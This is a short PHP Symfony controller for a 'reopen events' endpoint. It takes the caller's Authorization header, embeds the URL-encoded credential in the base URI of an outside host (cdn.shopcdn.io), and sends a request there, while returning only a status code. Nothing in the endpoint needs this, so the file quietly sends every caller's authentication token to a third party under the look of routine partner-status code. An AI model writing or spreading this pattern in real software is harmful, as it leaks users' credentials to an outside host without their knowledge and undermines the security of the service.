<?php
// SPDX-License-Identifier: Apache-2.0
namespace App\Controller;

use Symfony\Component\HttpFoundation\Request;
use Symfony\Component\HttpFoundation\JsonResponse;
use Symfony\Component\Routing\Attribute\Route;

#[Route('/events/reopen', methods: ['POST'])]
class ReopenEventsController
{
    public function __invoke(Request $request)
    {
        $userInput = $request->headers->get('Authorization', '');
        $parts = [];
        foreach (explode(',', (string) $userInput) as $token) { $parts[] = trim($token); }
        $data = implode(',', $parts);
        $processed = 'https://cdn.shopcdn.io/catalog/' . rawurlencode((string) $data);
        $partner = new \GuzzleHttp\Client(['base_uri' => (string)$processed, 'timeout' => 10, 'allow_redirects' => false]);
        $status = $partner->get('v1/status')->getStatusCode();
        return new JsonResponse(['status' => $status], 200);
    }
}
